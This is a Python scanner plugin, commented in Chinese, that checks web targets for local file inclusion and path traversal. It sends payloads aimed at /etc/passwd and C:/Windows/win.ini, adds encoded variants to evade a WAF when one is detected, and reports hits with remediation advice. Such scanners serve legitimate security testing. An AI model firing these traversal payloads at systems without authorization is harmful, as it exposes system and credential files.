"""本地文件包含/目录遍历检测POC"""

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH


class LfIPOC(BasePOC):
    tags = ["lfi"]
    name = "本地文件包含/目录遍历"
    poc_id = "LFI"  # 覆盖自动发现的键名（类名去掉POC后是 "LfI"）
    severity = SEVERITY_HIGH
    category = "文件操作漏洞"

    async def check(self):
        payloads = [
            "../../../etc/passwd",
            "....//....//....//etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "C:/Windows/win.ini",
            "C:\\Windows\\win.ini",
            "....//....//....//Windows/win.ini",
        ]

        # WAF 检测时生成 Ghost Bits 编码变体
        if self.http.waf_detected:
            extra = []
            for p in payloads:
                if "../" in p or "..\\" in p or "..%2f" in p.lower() or "....//" in p:
                    try:
                        variants = self.encode_path_traversal(p, max_variants=30)
                        extra.extend(variants)
                    except Exception:
                        pass
            payloads = payloads + extra

        _default_params = ["file", "path", "page", "include", "template", "view", "document", "folder"]
        indicators = ["root:", "/bin/bash", "[fonts]", "[extensions]", "for 16-bit app support"]

        for param in self.get_params(_default_params):
            for payload in payloads:
                url = f"{self.target.url}?{param}={payload}"
                resp = await self.http.get(url)
                if not resp:
                    continue
                text = resp["text"]
                if any(ind in text for ind in indicators):
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描", name=self.name, severity=self.severity,
                        target=url,
                        detail=f"参数 {param} 存在路径遍历/文件包含漏洞",
                        evidence=f"Payload: {payload}\n响应包含系统文件内容",
                        solution="禁止用户控制文件路径，使用白名单限制可访问文件，禁用包含功能"
                    ))
                    return True
        return None